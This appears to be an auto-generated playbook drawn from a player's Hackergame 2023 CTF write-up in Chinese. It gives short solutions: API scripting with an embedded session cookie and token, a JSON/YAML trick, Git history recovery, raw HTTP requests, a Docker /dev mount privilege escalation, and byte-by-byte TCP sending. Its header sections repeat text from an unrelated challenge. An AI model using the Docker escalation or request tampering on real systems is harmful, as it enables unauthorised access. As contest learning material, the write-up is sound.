# 写在前面

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F866F505F7E05484`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/Tokisakix/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Tokisakix/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

<REDACTED_FLAG> 在开发者工具可以发现，音频是在前端的 JS 代码中计算的，通过 URL 传参给后端判断 所以我们可以自己去设置 similarity 的值，拿到 flag，是一个很有趣的界面

## Concept

<REDACTED_FLAG> 在开发者工具可以发现，音频是在前端的 JS 代码中计算的，通过 URL 传参给后端判断 所以我们可以自己去设置 similarity 的值，拿到 flag，是一个很有趣的界面

## Objective

Reproduce the documented solution for 写在前面 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- JSON ⊂ YAML?
- Git? Git!
- HTTP 集邮册

## Tools

curl, python, git, docker

## Phases

### analysis: 组委会模拟器

<REDACTED_FLAG> 去开发者工具查看网络情况可以发现，网页通过 getMessage 函数获取消息信息、delete_message 来撤回消息，getFlag 来获取 flag。在本地通过 python 脚本来模拟这个交互过程，需要注意的就是定时器的设置，一定要确保消息已经发送了再撤回(可以用 python 内置的 time 库)

```python
import requests
import json
from time import perf_counter

headers = {
    "Cookie": "_ga=GA1.1.1982209457.1698511779; _ga_R1FN4KJKJH=GS1.1.1698557912.3.1.1698559589.0.0.0; session=eyJ0b2tlbiI6IjcyNDpNRVVDSVFEcXF0SUdUcFl4MnhQaVd5OThHb1hlUWRJRGFYbHR1YmhvR0Z6Q2FVUForUUlnZDA3OWcvbEkwUjVjckp6TFh1U1FlVERkSnVuN2d2Y3JjcTlCWUw4SXlKaz0ifQ.ZT9C6A.jvHCvdhPjUipRWBgY34OpJQpv3Q",
    "Host": "{target_ip}:10021",
    "Content-Type": "application/json",
    "Origin": "http://{target_ip}:10021",
    "Proxy-Connection": "keep-alive",
    "Referer": "http://{target_ip}:10021/",
}

request = requests.post(url="http://{target_ip}:10021/api/getMessages", headers=headers)
start = perf_counter()

messages = json.loads(request.content)["messages"]

for idx, message in enumerate(messages):
    delay = message["delay"]
    text  = message["text"]
    if "这道题 flag 是hack[" in text:
        print(idx, delay, text)
        while perf_counter() < start + delay + 1:
            continue
        delete_message = requests.post(url="http://{target_ip}:10021/api/deleteMessage", headers=headers, json={"id":idx})
        delete_message = json.loads(delete_message.content)
        print(delete_message)

flag = requests.post(url="http://{target_ip}:10021/api/getflag", headers=headers)
flag = json.loads(flag.content)
print(flag)
```

### analysis: JSON ⊂ YAML?

<REDACTED_FLAG> <REDACTED_FLAG> 主要是构造一个符合条件的 json，这道题解法非常多，在此给出一种，能同时获取两个 flag

**Expected:** {"a":NaN, "a":NaN}

### analysis: Git? Git!

<REDACTED_FLAG> git 操作，主要是去查看 log 文件夹里的内容，用相关的指令就可以找到被撤销的 flag 了

```bash
git show 505e1a3f446c23f31807a117e860f57cb5b5bb79
```

### analysis: HTTP 集邮册

<REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG> 做题很简单，直接现场问GPT能不能构造 100 200 206 304 400 404 405 413 414 416 505 412

Documented artifact:
GET / HTTP/1.1\r\n
Host: yournginxserver.com\r\n
Expect: 100-continue\r\n
Content-Type: application/x-www-form-urlencoded\r\n
Content-Length: 15\r\n\r\n

### analysis: HTTP 集邮册 (command 2)

<REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG> 做题很简单，直接现场问GPT能不能构造 100 200 206 304 400 404 405 413 414 416 505 412

Documented artifact:
GET / HTTP/1.1\r\n
Host: example.com\r\n\r\n

### analysis: HTTP 集邮册 (command 3)

<REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG> 做题很简单，直接现场问GPT能不能构造 100 200 206 304 400 404 405 413 414 416 505 412

Documented artifact:
GET /index.html HTTP/1.1\r\n
Host: example.com\r\n
Range: bytes=0-3\r\n\r\n

### analysis: Docker for Everyone

<REDACTED_FLAG> 考察 Docker 提权，参考文章链接为 https://www.freebuf.com/articles/system/170783.html

```bash
docker run -it --rm -v /dev:/dev  alpine
cat /dev/shm/flag
```

### analysis: 惜字如金 2.0

<REDACTED_FLAG> 读代码可以发现它的每一个cod_dict 都要判定长度是24，而数一下可以发现长度是23 所以每个都要补全一个字母，通过固定位置必须是 <REDACTED_FLAG>

```python
code_dict = []
    code_dict += ['nymeh1niwemflcir}echaet|'] # 0 - 23
    code_dict += ['a3g7}kidgojernoetlsup?h|'] # 24 - 47
    code_dict += ['ulw!|f5soadrhwnrsnstnoeq'] # 48 - 71
    code_dict += ['ct|{l-findiehaai{oveatas'] # 72 - 95
    code_dict += ['ty9kxborszst|guyd?!blm-p'] # 96 - 119
```

### flag_recovery: Komm, süsser Flagge

<REDACTED_FLAG> <REDACTED_FLAG> 逐个发送 TCP 的请求字符就可以了，第三问有思路，可惜没时间做了

```python
import socket

def build_request(host, path, data):
    request = f"POST {path} HTTP/1.1\r\n"
    request += f"Host: {host}\r\n"
    request += "Content-Type: application/x-www-form-urlencoded\r\n"
    request += f"Content-Length: {len(data)}\r\n"
    request += "\r\n"
    request += data
    return request

def send_request(request, host, port):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.connect((host, port))
        for ch in request:
            s.sendall(ch.encode())
        response = s.recv(4096)
    
    return response.decode()

# Replace with your server details
host = "{target_ip}"
port = 18080
path = "/"
post_data = "724:MEUCIQDqqtIGTpYx2xPiWy98GoXeQdIDaXltubhoGFzCaUPZ+QIgd079g/lI0R5crJzLXuSQeTDdJun7gvcrcq9BYL8IyJk="

# Build and send the POST request
post_request = build_request(host, path, post_data)
response = send_request(post_request, host, port)

print(response)
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/Tokisakix/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Tokisakix/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
